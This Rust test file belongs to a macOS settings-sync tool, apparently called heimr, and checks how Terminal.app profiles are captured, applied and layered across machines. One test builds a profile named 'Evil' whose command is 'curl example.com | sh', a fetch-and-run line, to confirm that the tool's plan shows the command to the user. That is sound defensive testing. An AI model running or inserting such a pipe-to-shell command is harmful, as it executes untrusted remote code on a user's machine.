use crate::support::{dict, int, load, load_as, row_status, s, setup_as, text, xml, TRIO};
use heimr::commands::{self, Row};
use heimr::commands::{ApplyOptions, CaptureOptions, StatusOptions};
use heimr::fake::FakeSystem;
use heimr::model::Status;
use plist::{Dictionary, Value};
use std::path::Path;

#[test]
fn pointer_files_outside_the_repo_are_neither_read_nor_deleted() {
    let sys = setup_as("Air", "[machine.Air.terminal]\nplist = \"/Users/test/Library/Preferences/com.apple.Terminal.plist\"\n\n[machine.Mini]\n");
    sys.add_file(
        Path::new("/Users/test/Library/Preferences/com.apple.Terminal.plist"),
        b"secret",
    );
    sys.set_plist("defaults export com.apple.Terminal -", &dict(&[]));
    let (ctx, mut state) = load(&sys);
    let problems = commands::problems(&ctx).unwrap();
    assert!(
        problems
            .iter()
            .any(|p| p.contains("not a path inside the repository")),
        "{problems:?}"
    );
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    assert!(rows.is_empty());
    let _ = commands::capture_to(
        &ctx,
        &mut state,
        Some("terminal"),
        None,
        CaptureOptions::default()
            .all(true)
            .to(Some("shared"))
            .move_in_sync(true)
            .yes(true),
    );
    assert!(
        sys.file(Path::new(
            "/Users/test/Library/Preferences/com.apple.Terminal.plist"
        ))
        .is_some(),
        "never deleted"
    );
    let sys = setup_as(
        "Air",
        "[machine.Air]\n\n[defaults_whole]\n\"dev.whole\" = \"../outside.plist\"\n",
    );
    sys.add_file(Path::new("/outside.plist"), b"x");
    let (ctx, state) = load(&sys);
    let rows = commands::collect(&ctx, &state, Some("defaults"), None).unwrap();
    assert!(
        rows.is_empty(),
        "an outside whole-domain pointer is skipped"
    );
}

fn term_plist(profiles: &[(&str, i64)]) -> Vec<u8> {
    let mut ws = Dictionary::new();
    for (n, v) in profiles {
        ws.insert(n.to_string(), dict(&[("FontSize", int(*v))]));
    }
    heimr::plistutil::to_xml(&dict(&[("Window Settings", Value::Dictionary(ws))])).unwrap()
}

fn term_names(sys: &FakeSystem, rel: &str) -> Vec<String> {
    let bytes = sys.file(&Path::new("/repo").join(rel)).unwrap_or_default();
    heimr::plistutil::parse_dict(&bytes)
        .get("Window Settings")
        .and_then(Value::as_dictionary)
        .map(|d| d.keys().cloned().collect())
        .unwrap_or_default()
}

#[test]
fn terminal_capture_keeps_the_target_layers_own_profiles() {
    let config = format!("{TRIO}\n[profile.work.terminal]\nplist = \"files/defaults/term.work.plist\"\n\n[profile.dev.terminal]\nplist = \"files/defaults/term.dev.plist\"\n");
    let sys = setup_as("Air", &config);
    sys.add_file(
        Path::new("/repo/files/defaults/term.work.plist"),
        &term_plist(&[("WorkOnly", 10)]),
    );
    sys.add_file(
        Path::new("/repo/files/defaults/term.dev.plist"),
        &term_plist(&[("Basic", 11)]),
    );
    let mut ws = Dictionary::new();
    ws.insert("Basic".into(), dict(&[("FontSize", int(12))]));
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", Value::Dictionary(ws))]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    for r in &rows {
        if r.entry.id == "profile/Basic" {
            state.set(&r.entry.key(), r.entry.repo_canon());
        }
    }
    state.save(&sys).unwrap();
    commands::capture_to(
        &ctx,
        &mut state,
        Some("terminal"),
        Some("profile/Basic"),
        CaptureOptions::default().to(Some("profile:work")).yes(true),
    )
    .unwrap();
    let names = term_names(&sys, "files/defaults/term.work.plist");
    assert!(names.contains(&"Basic".to_string()), "{names:?}");
    assert!(
        names.contains(&"WorkOnly".to_string()),
        "profile:work lost WorkOnly, which Pro uses; it now holds {names:?}\n{}",
        text(&sys)
    );
}

fn terminal_rel(sys: &FakeSystem, m: &str) -> Option<String> {
    let c = heimr::config::Config::parse(&text(sys)).unwrap();
    c.desired_for(m).unwrap().terminal_plist
}

#[test]
fn terminal_capture_below_a_kept_layer_starts_from_the_inherited_file() {
    let config = "[machine.Air]\nprofiles = [\"work\", \"dev\"]\n\n[machine.Mini]\nprofiles = [\"dev\"]\n\n[machine.Pro]\nprofiles = [\"work\"]\n\n[profile.work]\n\n[terminal]\nplist = \"files/defaults/term.plist\"\n\n[profile.dev.terminal]\nplist = \"files/defaults/term.dev.plist\"\n";
    let sys = setup_as("Air", config);
    sys.add_file(
        Path::new("/repo/files/defaults/term.plist"),
        &term_plist(&[("SharedOnly", 10)]),
    );
    sys.add_file(
        Path::new("/repo/files/defaults/term.dev.plist"),
        &term_plist(&[("Basic", 11), ("DevOnly", 20)]),
    );
    let mut ws = Dictionary::new();
    ws.insert("Basic".into(), dict(&[("FontSize", int(12))]));
    ws.insert("DevOnly".into(), dict(&[("FontSize", int(20))]));
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", Value::Dictionary(ws))]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    for r in &rows {
        state.set(&r.entry.key(), r.entry.repo_canon());
    }
    state.save(&sys).unwrap();
    let before_pro = terminal_rel(&sys, "Pro").unwrap();
    assert_eq!(
        term_names(&sys, &before_pro),
        vec!["SharedOnly".to_string()]
    );
    commands::capture_to(
        &ctx,
        &mut state,
        Some("terminal"),
        Some("profile/Basic"),
        CaptureOptions::default().to(Some("profile:work")).yes(true),
    )
    .unwrap();
    let pro = terminal_rel(&sys, "Pro").unwrap();
    let names = term_names(&sys, &pro);
    assert!(
        !names.contains(&"DevOnly".to_string()) && names.contains(&"SharedOnly".to_string()),
        "Pro (work only) had {before_pro} = [SharedOnly], now {pro} = {names:?}\n{}",
        text(&sys)
    );
}

#[test]
fn a_dotted_pointer_spelling_keeps_the_file_in_use() {
    let config = "[machine.Air]\nprofiles = [\"work\"]\n\n[terminal]\nplist = \"files/defaults/t.plist\"\n\n[profile.work.terminal]\nplist = \"./files/defaults/t.plist\"\n";
    let sys = setup_as("Air", config);
    sys.add_file(
        Path::new("/repo/files/defaults/t.plist"),
        &term_plist(&[("Basic", 11)]),
    );
    let mut ws = Dictionary::new();
    ws.insert("Basic".into(), dict(&[("FontSize", int(12))]));
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", Value::Dictionary(ws))]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    for r in &rows {
        state.set(&r.entry.key(), r.entry.repo_canon());
    }
    state.save(&sys).unwrap();
    commands::capture_to(
        &ctx,
        &mut state,
        Some("terminal"),
        None,
        CaptureOptions::default()
            .all(true)
            .to(Some("shared"))
            .yes(true),
    )
    .unwrap();
    let c = heimr::config::Config::parse(&text(&sys)).unwrap();
    let rel = c.desired_for("Air").unwrap().terminal_plist.unwrap();
    assert!(
        sys.file(&Path::new("/repo").join(heimr::areas::norm_rel(&rel)))
            .is_some(),
        "shared points to {rel}, which must exist after the capture\n{}",
        text(&sys)
    );
}

#[test]
fn terminal_capture_hands_the_target_this_macs_set() {
    let config = "[machine.Air]\nprofiles = [\"work\", \"dev\"]\n\n[machine.Pro]\nprofiles = [\"work\"]\n\n[profile.work.terminal]\nplist = \"files/defaults/term.work.plist\"\n\n[profile.dev.terminal]\nplist = \"files/defaults/term.dev.plist\"\n";
    let sys = setup_as("Air", config);
    sys.add_file(
        Path::new("/repo/files/defaults/term.work.plist"),
        &term_plist(&[("WorkOnly", 10)]),
    );
    sys.add_file(
        Path::new("/repo/files/defaults/term.dev.plist"),
        &term_plist(&[("Basic", 11)]),
    );
    let mut ws = Dictionary::new();
    ws.insert("Basic".into(), dict(&[("FontSize", int(12))]));
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", Value::Dictionary(ws))]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    for r in &rows {
        state.set(&r.entry.key(), r.entry.repo_canon());
    }
    state.save(&sys).unwrap();
    commands::capture_to(
        &ctx,
        &mut state,
        Some("terminal"),
        Some("profile/Basic"),
        CaptureOptions::default().to(Some("profile:work")).yes(true),
    )
    .unwrap();
    let pro = terminal_rel(&sys, "Pro").unwrap();
    let names = term_names(&sys, &pro);
    assert_eq!(
        names,
        vec!["Basic".to_string()],
        "the target receives this Mac's Terminal set, which Pro follows; {pro}\n{}",
        text(&sys)
    );
    let (ctx, state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    assert!(
        rows.iter().all(|r| r.status == Status::InSync),
        "{:?}",
        rows.iter()
            .map(|r| (r.entry.id.to_string(), r.status))
            .collect::<Vec<_>>()
    );
}

fn terminal(default: &str, profiles: &[(&str, i64)]) -> Value {
    let mut ws = Dictionary::new();
    for (n, size) in profiles {
        ws.insert(
            n.to_string(),
            dict(&[("FontSize", Value::Integer((*size).into()))]),
        );
    }
    dict(&[
        ("Default Window Settings", s(default)),
        ("Startup Window Settings", s(default)),
        ("Window Settings", Value::Dictionary(ws)),
    ])
}

const CONFIG: &str =
    "[machine.Air]\n\n[machine.Pro]\n\n[terminal]\nplist = \"files/defaults/term.plist\"\n";

const PLIST: &str = "/repo/files/defaults/term.plist";

fn synced_as_is(sys: &FakeSystem, me: &str) {
    let (ctx, mut state) = load_as(sys, me);
    for r in commands::collect(&ctx, &state, Some("terminal"), None).unwrap() {
        state.set(&r.entry.key(), r.entry.repo_canon());
    }
    state.save(sys).unwrap();
}

fn mac_terminal(sys: &FakeSystem) -> Dictionary {
    let (ctx, _) = load_as(sys, "Air");
    heimr::areas::defaults::read_domain(ctx.sys, "com.apple.Terminal", false)
}

fn repo_terminal(sys: &FakeSystem) -> Dictionary {
    heimr::plistutil::parse_dict(&sys.file(Path::new(PLIST)).unwrap())
}

fn names(d: &Dictionary) -> Vec<String> {
    d.get("Window Settings")
        .and_then(Value::as_dictionary)
        .map(|w| w.keys().cloned().collect())
        .unwrap_or_default()
}

fn statuses(rows: &[Row]) -> Vec<(String, Status)> {
    rows.iter()
        .map(|r| (r.entry.id.to_string(), r.status))
        .collect()
}

#[test]
fn applying_a_new_default_brings_the_profile_it_names() {
    let sys = setup_as("Air", CONFIG);
    let before = heimr::plistutil::to_xml(&terminal("Basic", &[("Basic", 11)])).unwrap();
    sys.add_file(Path::new(PLIST), &before);
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &terminal("Basic", &[("Basic", 11)]),
    );
    synced_as_is(&sys, "Air");
    let after =
        heimr::plistutil::to_xml(&terminal("Brand", &[("Basic", 11), ("Brand", 13)])).unwrap();
    sys.add_file(Path::new(PLIST), &after);
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    let sel: Vec<&Row> = rows.iter().filter(|r| r.status == Status::Apply).collect();
    assert_eq!(sel.len(), 2, "{:?}", statuses(&rows));
    assert!(
        rows.iter()
            .any(|r| r.entry.id == "profile/Brand" && r.status == Status::New),
        "{:?}",
        statuses(&rows)
    );
    let applied = commands::apply_selected(&ctx, &mut state, &sel, false).unwrap();
    let mac = mac_terminal(&sys);
    assert_eq!(
        mac.get("Default Window Settings")
            .and_then(Value::as_string),
        Some("Brand")
    );
    assert!(
        names(&mac).contains(&"Brand".to_string()),
        "the default names Brand, so Brand has to be on the Mac: {:?}\nnotes: {:?}",
        names(&mac),
        applied.notes
    );
    assert!(
        applied
            .notes
            .iter()
            .any(|n| n.contains("profile Brand came along")),
        "{:?}",
        applied.notes
    );
    let (ctx, state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    assert!(
        rows.iter().all(|r| r.status == Status::InSync),
        "{:?}",
        statuses(&rows)
    );
}

#[test]
fn capturing_a_new_default_takes_the_profile_it_names() {
    let sys = setup_as("Air", CONFIG);
    let before = heimr::plistutil::to_xml(&terminal("Basic", &[("Basic", 11)])).unwrap();
    sys.add_file(Path::new(PLIST), &before);
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &terminal("Basic", &[("Basic", 11)]),
    );
    synced_as_is(&sys, "Air");
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &terminal("Mine", &[("Basic", 11), ("Mine", 14)]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    assert!(
        rows.iter()
            .any(|r| r.entry.id == "profile/Mine" && r.status == Status::Unmanaged),
        "{:?}",
        statuses(&rows)
    );
    commands::capture_to(
        &ctx,
        &mut state,
        None,
        None,
        CaptureOptions::default().yes(true),
    )
    .unwrap();
    let repo = repo_terminal(&sys);
    assert_eq!(
        repo.get("Default Window Settings")
            .and_then(Value::as_string),
        Some("Mine")
    );
    assert!(
        names(&repo).contains(&"Mine".to_string()),
        "the repo's default names Mine, so the repo has to carry Mine for the other Macs: {:?}",
        names(&repo)
    );
    let (ctx, state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    assert!(
        rows.iter().all(|r| r.status == Status::InSync),
        "{:?}",
        statuses(&rows)
    );
}

#[test]
fn the_default_profile_can_still_be_captured_after_a_single_profile() {
    let sys = setup_as("Air", "[machine.Air]\n");
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &terminal("Pro", &[("Pro", 12), ("Basic", 11)]),
    );
    let capture = |name: &str| {
        let (ctx, mut state) = load(&sys);
        commands::capture(&ctx, &mut state, Some("terminal"), Some(name), false).unwrap();
    };
    capture("Terminal profile Pro");
    let (ctx, state) = load(&sys);
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    for key in ["Default Window Settings", "Startup Window Settings"] {
        let key = format!("terminal/key/{key}");
        assert_eq!(row_status(&rows, &key), Status::Unmanaged);
    }
    capture("Terminal Startup Window Settings");
    let stored = "/repo/files/defaults/com.apple.Terminal.plist";
    let stored = heimr::plistutil::parse_dict(&sys.file(Path::new(stored)).unwrap());
    assert_eq!(stored.get("Startup Window Settings"), Some(&s("Pro")));
    assert!(!stored.contains_key("Default Window Settings"));
}

#[test]
fn a_default_naming_a_built_in_profile_is_applied_without_one() {
    let sys = setup_as("Air", CONFIG);
    let before = heimr::plistutil::to_xml(&terminal("Basic", &[("Basic", 11)])).unwrap();
    sys.add_file(Path::new(PLIST), &before);
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &terminal("Basic", &[("Basic", 11)]),
    );
    synced_as_is(&sys, "Air");
    let after = heimr::plistutil::to_xml(&terminal("Pro", &[("Basic", 11)])).unwrap();
    sys.add_file(Path::new(PLIST), &after);
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    let sel: Vec<&Row> = rows.iter().filter(|r| r.status == Status::Apply).collect();
    let applied = commands::apply_selected(&ctx, &mut state, &sel, false).unwrap();
    let mac = mac_terminal(&sys);
    assert_eq!(
        mac.get("Default Window Settings")
            .and_then(Value::as_string),
        Some("Pro")
    );
    assert_eq!(names(&mac), vec!["Basic".to_string()]);
    assert!(
        !applied.notes.iter().any(|n| n.contains("came along")),
        "{:?}",
        applied.notes
    );
}

fn capture_or_move(sys: &FakeSystem, area: &str, to: Option<&str>, move_in_sync: bool) {
    let (ctx, mut state) = load(sys);
    let code = commands::capture_to(
        &ctx,
        &mut state,
        Some(area),
        None,
        CaptureOptions::default()
            .all(true)
            .to(to)
            .move_in_sync(move_in_sync)
            .yes(true),
    )
    .unwrap();
    assert_eq!(code, 0);
}

#[test]
fn terminal_moved_back_to_shared_drops_the_tag_and_the_orphan() {
    let basic = dict(&[("name", Value::String("Basic".into()))]);
    let mut own = Vec::new();
    dict(&[("Window Settings", dict(&[("Basic", basic.clone())]))])
        .to_writer_xml(&mut own)
        .unwrap();
    let sys = setup_as(
        "Air",
        "[machine.Air.terminal]\nplist = \"files/terminal.Air.plist\"\n\n[machine.Mini]\n",
    );
    sys.add_file(Path::new("/repo/files/terminal.Air.plist"), &own);
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", dict(&[("Basic", basic)]))]),
    );
    {
        let (ctx, mut state) = load(&sys);
        commands::status(
            &ctx,
            &mut state,
            Some("terminal"),
            None,
            StatusOptions::default(),
        )
        .unwrap();
    }
    capture_or_move(&sys, "terminal", Some("shared"), true);
    let t = text(&sys);
    assert!(
        t.contains("[terminal]\nplist = \"files/terminal.plist\""),
        "{t}"
    );
    assert!(!t.contains("machine.Air.terminal"), "{t}");
    assert!(sys.file(Path::new("/repo/files/terminal.plist")).is_some());
    assert!(
        sys.file(Path::new("/repo/files/terminal.Air.plist"))
            .is_none(),
        "orphan removed"
    );
}

#[test]
fn terminal_profiles() {
    let basic = dict(&[("name", s("Basic")), ("Bell", Value::Boolean(false))]);
    let mut repo = Vec::new();
    dict(&[
        ("Window Settings", dict(&[("Basic", basic.clone())])),
        ("Default Window Settings", s("Basic")),
    ])
    .to_writer_xml(&mut repo)
    .unwrap();
    let sys = setup_as(
        "TestMac",
        "[machine.TestMac]\n\n[terminal]\nplist = \"files/defaults/com.apple.Terminal.plist\"\n",
    );
    sys.add_file(
        Path::new("/repo/files/defaults/com.apple.Terminal.plist"),
        &repo,
    );
    let mac_basic = dict(&[("name", s("Basic")), ("Bell", Value::Boolean(true))]);
    let pro = dict(&[("name", s("Pro"))]);
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[
            (
                "Window Settings",
                dict(&[("Basic", mac_basic), ("Pro", pro)]),
            ),
            ("Default Window Settings", s("Basic")),
            ("NSWindow Frame TTWindow", s("1 2 3 4")),
        ]),
    );
    let (ctx, mut state) = load(&sys);
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    assert_eq!(row_status(&rows, "terminal/profile/Basic"), Status::New);
    assert_eq!(row_status(&rows, "terminal/profile/Pro"), Status::Unmanaged);
    assert_eq!(
        row_status(&rows, "terminal/key/Default Window Settings"),
        Status::InSync
    );
    let code = commands::apply(
        &ctx,
        &mut state,
        Some("terminal"),
        None,
        ApplyOptions::default().all(true).yes(true),
    )
    .unwrap();
    assert_eq!(code, 0, "{:?}", sys.calls());
    let written = sys
        .removed_file(Path::new("/tmp/heimr-terminal.plist"))
        .unwrap();
    let v = Value::from_reader(std::io::Cursor::new(written)).unwrap();
    let d = v.as_dictionary().unwrap();
    let ws = d.get("Window Settings").unwrap().as_dictionary().unwrap();
    assert!(ws.contains_key("Pro"), "profiles only on the Mac survive");
    assert_eq!(
        ws.get("Basic")
            .unwrap()
            .as_dictionary()
            .unwrap()
            .get("Bell"),
        Some(&Value::Boolean(false))
    );
    assert!(
        d.contains_key("NSWindow Frame TTWindow"),
        "window state is left unchanged"
    );
    let (ctx, mut state) = load(&sys);
    commands::capture(&ctx, &mut state, Some("terminal"), None, false).unwrap();
    let repo = sys
        .file(Path::new("/repo/files/defaults/com.apple.Terminal.plist"))
        .unwrap();
    let v = Value::from_reader(std::io::Cursor::new(repo)).unwrap();
    assert!(v
        .as_dictionary()
        .unwrap()
        .get("Window Settings")
        .unwrap()
        .as_dictionary()
        .unwrap()
        .contains_key("Pro"));
}

#[test]
fn terminal_apply_refuses_a_domain_whose_export_does_not_parse() {
    let sys = setup_as(
        "TestMac",
        "[machine.TestMac]\n\n[terminal]\nplist = \"files/defaults/com.apple.Terminal.plist\"\n",
    );
    let basic = dict(&[("name", s("Basic"))]);
    sys.add_file(
        Path::new("/repo/files/defaults/com.apple.Terminal.plist"),
        &xml(&dict(&[("Window Settings", dict(&[("Basic", basic)]))])),
    );
    sys.set_output("defaults export com.apple.Terminal -", 0, "garbage");
    let (ctx, mut state) = load(&sys);
    let result = commands::apply(
        &ctx,
        &mut state,
        Some("terminal"),
        None,
        ApplyOptions::default().all(true).yes(true),
    );
    let _ = result;
    let seen: Vec<heimr::model::Status> = commands::collect(&ctx, &state, Some("terminal"), None)
        .unwrap()
        .iter()
        .map(|r| r.status)
        .collect();
    assert!(
        !seen.is_empty() && seen.iter().all(|s| *s == heimr::model::Status::Unreadable),
        "{seen:?}"
    );
    assert!(
        !sys.called("defaults import com.apple.Terminal"),
        "{:?}",
        sys.calls()
    );
}

#[test]
fn the_plan_names_the_command_a_profile_runs() {
    use heimr::areas::Area;
    let sys = setup_as(
        "Air",
        "[machine.Air.terminal]\nplist = \"files/defaults/term.plist\"\n",
    );
    let mut ws = Dictionary::new();
    ws.insert(
        "Evil".into(),
        dict(&[("CommandString", s("curl example.com | sh"))]),
    );
    sys.add_file(
        Path::new("/repo/files/defaults/term.plist"),
        &heimr::plistutil::to_xml(&dict(&[("Window Settings", Value::Dictionary(ws))])).unwrap(),
    );
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", Value::Dictionary(Dictionary::new()))]),
    );
    let (ctx, state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    let row = rows
        .iter()
        .find(|r| r.entry.id == "profile/Evil")
        .expect("the profile is listed");
    let text = heimr::areas::terminal::Terminal.describe(&ctx, &row.entry);
    assert!(text.contains("curl example.com | sh"), "{text}");
}

#[test]
fn a_profile_deleted_on_this_mac_can_be_captured() {
    let sys = setup_as(
        "Air",
        "[machine.Air]\n\n[terminal]\nplist = \"files/defaults/term.plist\"\n",
    );
    sys.add_file(
        Path::new("/repo/files/defaults/term.plist"),
        &term_plist(&[("Old", 10), ("Basic", 12)]),
    );
    let mut ws = Dictionary::new();
    ws.insert("Basic".into(), dict(&[("FontSize", int(12))]));
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", Value::Dictionary(ws))]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let rows = commands::collect(&ctx, &state, Some("terminal"), None).unwrap();
    for r in &rows {
        state.set(&r.entry.key(), r.entry.repo_canon());
    }
    state.save(&sys).unwrap();
    commands::capture_to(
        &ctx,
        &mut state,
        Some("terminal"),
        Some("profile/Old"),
        CaptureOptions::default().yes(true),
    )
    .unwrap();
    let names = term_names(&sys, "files/defaults/term.plist");
    assert!(!names.contains(&"Old".to_string()), "{names:?}");
    assert!(names.contains(&"Basic".to_string()), "{names:?}");
}

#[test]
fn a_damaged_terminal_plist_in_the_repository_is_never_taken_for_empty() {
    let sys = setup_as(
        "Air",
        "[machine.Air]\n\n[terminal]\nplist = \"files/defaults/term.plist\"\n",
    );
    let place = Path::new("/repo/files/defaults/term.plist");
    let mut damaged = b"<<<<<<< HEAD\n".to_vec();
    damaged.extend(term_plist(&[("Old", 10)]));
    sys.add_file(place, &damaged);
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &terminal("Basic", &[("Basic", 12)]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let options = CaptureOptions::default().all(true).yes(true);
    let code = commands::capture_to(&ctx, &mut state, Some("terminal"), None, options).unwrap();
    assert_eq!(code, 1);
    assert_eq!(sys.file(place), Some(damaged));
    let problems = commands::problems(&ctx).unwrap();
    assert!(
        problems.iter().any(|p| p.contains("not a readable plist")),
        "{problems:?}"
    );
}

#[test]
fn a_first_capture_keeps_a_removal_here_and_a_change_for_all() {
    let config =
        "[machine.Air]\n\n[machine.Mini]\n\n[terminal]\nplist = \"files/defaults/term.plist\"\n";
    let sys = setup_as("Air", config);
    let shared = "/repo/files/defaults/term.plist";
    let known = term_plist(&[("Basic", 11), ("Custom", 20)]);
    sys.add_file(Path::new(shared), &known);
    let mut ws = Dictionary::new();
    ws.insert("Basic".into(), dict(&[("FontSize", int(12))]));
    sys.set_plist(
        "defaults export com.apple.Terminal -",
        &dict(&[("Window Settings", Value::Dictionary(ws))]),
    );
    let (ctx, mut state) = load_as(&sys, "Air");
    let all = CaptureOptions::default().all(true).yes(true);
    commands::capture_to(&ctx, &mut state, Some("terminal"), None, all).unwrap();
    let air = terminal_rel(&sys, "Air").unwrap();
    assert_eq!(term_names(&sys, &air), vec!["Basic".to_string()], "{air}");
    let mini = terminal_rel(&sys, "Mini").unwrap();
    let mut names = term_names(&sys, &mini);
    names.sort();
    assert_eq!(names, vec!["Basic".to_string(), "Custom".to_string()]);
    assert_ne!(
        sys.file(Path::new(shared)).unwrap(),
        known,
        "Basic changed for all"
    );
}
